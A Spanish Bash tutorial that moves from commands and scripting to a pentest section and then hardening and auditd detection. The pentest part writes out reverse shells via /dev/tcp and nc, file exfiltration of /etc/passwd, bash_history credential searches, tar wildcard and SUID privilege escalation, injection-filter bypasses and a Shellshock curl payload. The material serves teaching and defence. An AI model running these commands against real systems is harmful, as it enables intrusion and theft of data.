---
title: "Bash: qué es, comandos, scripts y uso en pentesting"
description: "Bash desde cero: qué es, comandos básicos, scripts con if, for y arrays, reverse shell en pentest, errores que dan root y cómo escribir scripts más seguros."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bash es la shell más extendida en Linux: el programa que lee los comandos escritos en la terminal y los ejecuta.** Aquí partes de los comandos básicos y llegas a escribir scripts de verdad. Después, el lado ofensivo: reverse shells, scripts de root que se dejan explotar y filtros que hay que saltarse en un laboratorio. Al final, cómo cerrar esas puertas.

## ¿Qué es Bash en Linux?

Bash es un programa que lee un comando, lo ejecuta y te muestra el resultado. Su nombre viene de **Bourne-Again Shell**. Programas así se llaman **shell**, y Bash es la más usada en Linux: ya viene instalada en Ubuntu, Debian, Kali y en casi cualquier sitio.

También es un lenguaje. Los comandos que escribes a mano puedes guardarlos en un archivo de texto, añadirles condiciones y repeticiones, y lanzarlos todos juntos. Ese archivo es un **script de Bash**.

### Diferencias entre terminal, shell y Bash

Son tres cosas distintas que se abren juntas, por eso se confunden:

![Del comando que escribes al sistema que lo ejecuta](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgTGEgdmVudGFuYSBkb25kZSBlc2NyaWJlcyB5IGxlZXMmcXVvdDssICZxdW90O0Jhc2ggfCBMYSBzaGVsbDogZW50aWVuZGUgZWwgY29tYW5kbyB5IGxvIGxhbnphJnF1b3Q7LCAmcXVvdDtMaW51eCB8IEVsIHNpc3RlbWEgcXVlIGVqZWN1dGEgZWwgcHJvZ3JhbWEmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiBUZXJtaW5hbDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5MYSB2ZW50YW5hIGRvbmRlIGVzY3JpYmVzIHkgbGVlczwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMTA3IiB4Mj0iMjgwIiB5Mj0iMTQ1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMTQ3IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gQmFzaDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjIxMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TGEgc2hlbGw6IGVudGllbmRlIGVsIGNvbWFuZG8geSBsbyBsYW56YTwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+My4gTGludXg8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkVsIHNpc3RlbWEgcXVlIGVqZWN1dGEgZWwgcHJvZ3JhbWE8L3RleHQ+Cjwvc3ZnPgo=)

La terminal es la pantalla, la shell es quien te escucha y Bash es una de las shells posibles. Para saber cuál estás usando:

```bash
# La shell asignada a tu usuario
echo $SHELL

# La versión de Bash
bash --version
```

### Zsh vs Bash: qué cambia

| Shell | Dónde la encuentras | Cuándo importa |
| --- | --- | --- |
| Bash | Casi todas las distribuciones de Linux | La opción habitual para los scripts |
| sh | En todas partes: en Ubuntu es un enlace a `dash` | Scripts básicos y sistemas reducidos |
| Zsh | macOS y Kali Linux | Cómoda para usar a mano, con más sugerencias |

La diferencia que de verdad te da problemas es la que hay entre Bash y `sh`. Los arrays, los dobles corchetes `[[ ]]` y las conexiones con `/dev/tcp` no existen en `dash`. Si un comando copiado de una guía falla sin motivo, seguramente lo está leyendo `sh`: escribe `bash` y vuelve a intentarlo.

Oh My Bash y Oh My Zsh no son otras shells. Son colecciones de temas y atajos que se añaden a la que ya tienes.

### Git Bash y Bash en Windows

En Windows tienes dos caminos, y sirven para cosas distintas.

- **Git Bash** viene con Git for Windows. Es una emulación: tienes Git y los comandos más comunes, pero siempre trabajas en Windows. Sirve para los repositorios y para scripts pequeños.
- **WSL** instala un Linux de verdad dentro de Windows, por defecto Ubuntu. Es la opción adecuada para aprender Bash y para las herramientas de seguridad.

Para WSL, abre PowerShell como administrador, ejecuta este comando y reinicia:

```powershell
wsl --install
```

### Descargar Git Bash y dar los primeros pasos

Descarga Git Bash, que viene en el paquete Git for Windows, desde `gitforwindows.org`, o instálalo desde PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Después, abre **Git Bash** desde el menú Inicio, o haz clic derecho sobre una carpeta. Al principio hay dos cosas que despistan: las unidades se escriben de otra forma, así que `C:\Users` pasa a ser `/c/Users`, y para pegar se usa Mayús+Insert, no Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

En un pentest a una máquina Windows, busca esta instalación: trae consigo `bash`, `ssh` y `curl`, programas de verdad que la empresa ya ha aprobado.

## Los comandos de Bash que conviene saber primero

Con estos te mueves por el sistema, lees archivos y buscas lo que necesitas:

| Comando | Qué hace |
| --- | --- |
| `pwd` | Indica en qué carpeta estás |
| `ls -la` | Lista los archivos, también los ocultos, con sus permisos |
| `cd /etc` | Entra en una carpeta |
| `cat file.txt` | Muestra un archivo |
| `cp`, `mv`, `rm` | Copia, mueve, borra |
| `grep testo file.txt` | Busca un texto en un archivo |
| `chmod +x script.sh` | Hace ejecutable un archivo |
| `man bash` | Abre el manual de Bash |

`rm` no tiene papelera: lo que borras se pierde. Para la lista completa, consulta la de los 100 comandos de Linux más usados.

### Pipes y redirecciones: unir comandos

La **pipe** (`|`) pasa el resultado de un comando al siguiente. La **redirección** (`>`) lo envía a un archivo. Los tres canales tienen número: 0 es la entrada, 1 el resultado, 2 los errores.

```bash
# Solo las líneas que contienen bash
cat /etc/passwd | grep bash

# Guarda el resultado (sobrescribe el archivo)
ls > list.txt

# Añade al final, sin borrar
ls >> list.txt

# Resultado y errores en el mismo archivo
ls /etc /missing > all.txt 2>&1

# Descarta los errores
find / -name "*.conf" 2>/dev/null
```

Para encadenar: `&&` ejecuta el segundo comando solo si el primero tiene éxito, `||` solo si falla, y `;` en cualquier caso.

## Bash scripting: escribe tu primer script

Crea un archivo `hello.sh` con este contenido:

```bash
#!/bin/bash
# Saluda a la persona indicada
name="$1"
echo "Hello $name"
```

La primera línea se llama **shebang** e indica con qué programa leer el archivo: `/bin/bash` es la ruta de Bash. Las líneas que empiezan por `#` son comentarios. `$1` es la primera palabra que escribes después del nombre del script. Hazlo ejecutable y ejecútalo:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

`./` hace falta porque Bash busca los programas solo en las carpetas enumeradas en la variable `PATH`, y la carpeta en la que estás normalmente no está ahí.

### Variables, comillas y entrada

Una variable se crea sin espacios alrededor del igual y se lee con el dólar. Las comillas deciden cómo se interpreta:

```bash
name="Hackita"

# Imprime: Hello Hackita
echo "Hello $name"

# Imprime: Hello $name
echo 'Hello $name'

# El resultado de un comando dentro de una variable
today=$(date +%F)

# Pide un valor a quien usa el script
read -rp "Address: " ip
```

Acostúmbrate a escribir siempre `"$name"`, con comillas dobles. Sin ellas, un nombre con un espacio se convierte en dos. En nuestra prueba, `ls` sobre `report finale.txt` buscó dos archivos distintos y no encontró ninguno. Más adelante verás que este mismo error puede abrirle una puerta a un atacante.

### Arrays en Bash

Un array en Bash es una lista dentro de una sola variable. Se cuenta desde cero:

```bash
hosts=(web01 web02 db01)

# El primer elemento: web01
echo "${hosts[0]}"

# Cuántos hay: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### If then en Bash: if, elif y else

En el if then de Bash, el espacio después de `[[` y antes de `]]` es obligatorio. Es lo primero que conviene revisar cuando un `if` falla.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Condición | Es verdadera cuando |
| --- | --- |
| `-f` | El archivo existe y es un archivo normal |
| `-d` | Existe y es una carpeta |
| `-z` | El texto está vacío |
| `==` y `!=` | Los textos son iguales o distintos |
| `-eq`, `-gt`, `-lt` | Números: igual, mayor, menor |

### Bucle for en Bash, while y until

El `for` se repite con cada elemento, el `while` mientras una condición sea verdadera, y `until` hasta que se vuelva verdadera:

```bash
# Diez vueltas
for i in {1..10}; do
  echo "$i"
done

# Cada archivo de texto de la carpeta
for f in *.txt; do
  echo "$f"
done

# Un archivo leído línea a línea
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Hasta llegar a cero
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

No escribas `for f in $(ls *.txt)`: un archivo con un espacio en el nombre se parte en dos. `*.txt` por sí solo hace lo correcto.

### Funciones en Bash

Una función da nombre a un grupo de comandos. Dentro, `$1` es el primer valor que le pasas, y `local` mantiene la variable solo dentro de ella:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Parar ante errores: set, trap y exit code

Cada comando termina con un número, el **exit code**: 0 significa éxito, y cualquier otro valor es un problema. Lo lees con `echo $?`. Por defecto, Bash sigue adelante incluso después de un error. Estas líneas al principio del script lo vuelven más prudente:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` se detiene en el primer comando que falla, salvo excepciones como los comandos dentro de un `if`.
- `-u` se detiene si usas una variable que no existe.
- `pipefail` detecta los errores en medio de una pipe: sin él, `false | true` parece exitoso.
- `trap ... EXIT` borra el archivo temporal pase lo que pase.

Antes de usar un script, pásalo por **ShellCheck** con `shellcheck script.sh`: encuentra por sí solo las comillas que faltan. Para ver cada línea mientras se ejecuta, usa `bash -x script.sh`.

## Bash en un pentest

En un servidor Linux comprometido casi siempre hay Bash, y por el simple hecho de existir no dispara alarmas. Por eso es una de las primeras herramientas de quien ataca: MITRE lo cataloga como la técnica T1059.004. Los comandos que siguen son para laboratorios, CTF y pruebas autorizadas por escrito.

### Reverse shell con Bash

En una **reverse shell** es la máquina comprometida la que se conecta a la tuya. Suele funcionar porque los cortafuegos vigilan más lo que entra que lo que sale.

![Reverse shell: es la víctima la que abre la conexión](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM0NSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdGFjYW50ZSB8IFNlcnZpZG9yIGNvbXByb21ldGlkbyZxdW90OywgJnF1b3Q7ISAyICZndDsgMSB8IEFicmUgdW5hIGNvbmV4acOzbiBoYWNpYSBlbCBhdGFjYW50ZSZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBFbnbDrWEgdW4gY29tYW5kbywgcG9yIGVqZW1wbG8gaWQmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgRGV2dWVsdmUgZWwgcmVzdWx0YWRvJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM0NSIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxMDAiIHgyPSIxNDYiIHkyPSIzMzMiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDE0IiB5MT0iMTAwIiB4Mj0iNDE0IiB5Mj0iMzMzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iOTEuNTc4NCIgeT0iMTE0IiB3aWR0aD0iMzc2Ljg0MyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gQWJyZSB1bmEgY29uZXhpw7NuIGhhY2lhIGVsIGF0YWNhbnRlPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIxNjMiIHgyPSIxNTAiIHkyPSIxNjMiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9Ijk5LjQ3NSIgeT0iMTg3IiB3aWR0aD0iMzYxLjA1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjA5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBFbnbDrWEgdW4gY29tYW5kbywgcG9yIGVqZW1wbG8gaWQ8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjIzNiIgeDI9IjQxMCIgeTI9IjIzNiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTU3LjA2MiIgeT0iMjYwIiB3aWR0aD0iMjQ1Ljg3NSIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjI4MiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gRGV2dWVsdmUgZWwgcmVzdWx0YWRvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzMDkiIHgyPSIxNTAiIHkyPSIzMDkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI2OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+QXRhY2FudGU8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TZXJ2aWRvcjwvdGV4dD4KICA8dGV4dCB4PSI0MTQiIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPmNvbXByb21ldGlkbzwvdGV4dD4KPC9zdmc+Cg==)

Primero ponte a la escucha y luego ejecuta la segunda línea en el objetivo:

```bash
# En tu máquina
nc -lvnp <PORT>

# En el objetivo
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` no es un archivo: es Bash, que al encontrarse esa ruta abre una conexión. `>&` envía allí resultados y errores, y `0>&1` toma de allí los comandos. El `bash -c` externo hace falta porque a menudo el comando lo lee `sh`, que responde así:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Si no hay Bash pero sí `nc`, usa una pipe con nombre:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

Si no llega nada, prueba con un puerto por el que normalmente se permita salir, como el 443 o el 80.

### Estabilizar la shell (TTY)

La shell recién obtenida es incómoda: Ctrl+C la cierra, `su` a veces se niega a arrancar y las flechas no funcionan. Le falta una **TTY**, es decir, una terminal de verdad. Se la das así:

1. En el objetivo: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Sin Python: `script /dev/null -qc /bin/bash`.
2. Pulsa Ctrl+Z para poner la shell en pausa y volver a tu máquina.
3. En tu máquina: `stty raw -echo; fg`. Pulsa Intro.
4. En el objetivo: `export TERM=xterm-256color`, y después `stty rows <ROWS> columns <COLUMNS>` con los números que `stty size` te da en otra terminal tuya.

### Puertos y archivos sin instalar nada

En el objetivo, [Nmap](/es/articulos/nmap/) suele faltar. Bash ya sabe probar un puerto y enviar un archivo:

```bash
# Puertos abiertos en una máquina interna
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# En tu máquina: recibes
nc -lvnp <PORT> > loot.txt

# En el objetivo: envías
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

Los datos se transfieren en texto plano. En una prueba real, los datos del cliente solo se copian si el contrato lo prevé, y cifrados.

### Qué buscar nada más entrar

Tres comprobaciones rápidas antes de lanzar herramientas ruidosas:

```bash
# Contraseñas escritas en la línea de comandos
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Scripts que puedes modificar
find / -type f -name "*.sh" -writable 2>/dev/null

# Qué puedes ejecutar como root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

El historial suele ser el camino más corto. En nuestro ejemplo de laboratorio:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Una contraseña y otro servidor donde probarla. Para una búsqueda completa, pasa a la enumeración en Linux o a LinPEAS.

### De un script defectuoso a root

Cuando root ejecuta un script, desde `sudo` o desde una tarea cron, cada error dentro de ese script es una posible escalada. Léelo buscando estos seis casos. Los hemos probado todos en Bash 5.2:

| Qué encuentras | Qué haces con ello |
| --- | --- |
| `[[ $SECRET == $input ]]` sin comillas | Escribe `*` como contraseña y entras |
| `eval` con un valor tuyo | Añade `; id` y se ejecuta |
| `[[ "$n" -eq 0 ]]` con un valor tuyo | `a[$(id >&2)]` ejecuta `id` |
| Un comando sin ruta completa | Pon el tuyo en una carpeta que vaya antes en `PATH` |
| `tar czf backup.tgz *` en una carpeta donde puedes escribir | Creas archivos con nombres que `tar` lee como opciones |
| Un script que puedes modificar | Añades una línea y esperas |

El primero merece atención, porque parece código correcto:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

Dentro de `[[ ]]`, lo que va a la derecha de `==` sin comillas es un patrón, y `*` significa «cualquier cosa». Con `*` entramos. Hay algo peor: `S*` pasa la comprobación y `A*` no, así que probando una letra cada vez sacas la contraseña completa. El remedio son dos comillas: `"$input"`.

Para el comodín de `tar`, desde la carpeta donde root hará la copia:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bash sustituye `*` por los nombres de los archivos, y `tar` toma dos de esos nombres por opciones. Si el script usa `./*`, el truco no funciona. Los demás caminos están en la guía de escalada de privilegios en Linux.

### Bash con SUID y sudo

**SUID** es un permiso que hace que un programa se ejecute con los derechos de su propietario. Si `bash` lo tiene y es de root, basta con esto:

```bash
# Bash con SUID
bash -p

# Bash permitido por sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

Lo que cuenta es `euid=0`: actúas como root. Sin `-p`, Bash renuncia por sí solo a esos derechos y te quedas como el usuario de antes. Es el error típico de quien encuentra el archivo correcto y cree que no funciona. Para los demás programas explotables está GTFOBins.

### Saltarse los filtros de una inyección de comandos

Si un sitio pasa tu texto a una shell pero bloquea los espacios o ciertas palabras, Bash acepta muchas formas del mismo comando:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` contiene el espacio, y las comillas y las barras invertidas desaparecen antes de ejecutarse. Para quien defiende, la lección es clara: una lista de palabras prohibidas no basta. El texto del usuario no debe llegar nunca a una shell.

### Salir de una shell restringida (rbash)

`rbash` es Bash con prohibiciones: nada de `cd`, nada de `/` en los nombres de los comandos, nada de redirecciones. Mira qué te queda con `compgen -c` y `echo $PATH`. Si entre los comandos permitidos hay otra shell, las prohibiciones terminan ahí:

```bash
bash

# Directamente al entrar por SSH
ssh user@<IP> -t "bash --noprofile"
```

Lo mismo vale para los programas que abren una shell en su interior, como `vim` o `less`.

### Shellshock (CVE-2014-6271)

Hasta la versión 4.3, Bash ejecutaba los comandos ocultos al final de una variable de entorno. Bastaba una página web CGI (el antiguo método para que un script respondiera a peticiones web) para controlar el servidor. Hoy lo encuentras en equipos que nunca se han actualizado y en las CTF.

```bash
# Comprobación en la máquina: si muestra VULNERABLE, lo es
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Comprobación remota
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Ejecución de un comando
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

En una versión actual, el primer comando solo imprime `test`.

## Defenderse: scripts seguros y controles

Casi todos los ataques de arriba parten de un script escrito a toda prisa. Para los que se ejecutan como root:

- **Comillas alrededor de cada variable**, incluso a la derecha de `==`.
- **Nada de `eval`** con valores que llegan desde fuera.
- **Comprueba los números** antes de usarlos: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Rutas completas** para los comandos, o `PATH=/usr/bin:/bin` en las primeras líneas.
- **`./*` en lugar de `*`** cuando pasas archivos a un comando.
- **Permisos**: script y carpeta deben ser de root y solo root debe poder modificarlos.
- **Contraseñas fuera de los scripts** y de la línea de comandos, donde acaban en el historial y en la lista de procesos.

Busca también los archivos SUID que no reconozcas: una copia de `bash` con ese permiso es una puerta dejada abierta. Revisa además `~/.bashrc`: una línea añadida ahí se ejecuta en cada nueva shell interactiva, y es una forma sencilla de quedarse dentro.

### Qué mirar en los logs

El historial de Bash no es una prueba. El usuario puede desactivarlo o borrarlo, y con `HISTCONTROL=ignorespace` basta un espacio delante del comando para no dejar rastro. Hace falta algo que el usuario no controle, como `auditd`. Esta regla registra cada programa ejecutado por el usuario del servidor web (el 33 en Debian y Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Una shell iniciada por el servidor web**: si `www-data` lanza `bash` o `sh`, hay que averiguar por qué cuanto antes.
- **Bash con una conexión abierta hacia el exterior**: normalmente no abre ninguna. Es señal de una reverse shell.
- **`base64 -d` seguido de `bash`**: alguien está ocultando un comando.

Bloquea también las conexiones salientes que el servidor no necesita. Es la medida que más reverse shells frena con menos trabajo.

## Preguntas frecuentes sobre Bash

### ¿Bash es un lenguaje de programación?

Es una shell con un lenguaje de scripting integrado: tiene variables, condiciones, bucles y funciones. Es ideal para encadenar otros programas. Para cálculos complejos o datos estructurados conviene Python.

### ¿Qué diferencia hay entre shell y Bash?

Shell es la categoría, y Bash es una implementación concreta. También Zsh, Fish y `sh` son shells.

### ¿Qué significa -f en un if de Bash?

Comprueba que la ruta exista y sea un archivo normal. `if [ -f /etc/passwd ]` es verdadero; con `/etc` es falso porque es una carpeta: para esa se usa `-d`.

### Docker exec bash: ¿cómo abro Bash en un contenedor?

Con `docker exec -it <CONTAINER> bash`. Si responde que `bash` no existe, la imagen es reducida: usa `docker exec -it <CONTAINER> sh`.

### ¿Cómo creo un alias en Bash?

Escribe `alias ll='ls -la'`. Vale hasta que cierres la terminal. Para conservarlo, añade la misma línea al final de `~/.bashrc` y abre una terminal nueva.

### ¿Cómo vuelvo a Bash si uso Zsh?

Para probarlo escribe `bash`, y con `exit` vuelves atrás. Para cambiar de shell de forma permanente usa `chsh -s /bin/bash`, luego cierra sesión y vuelve a entrar.

## Fuentes

- [Página de manual de bash(1) en Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Instalar WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Intérprete de comandos y scripts: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
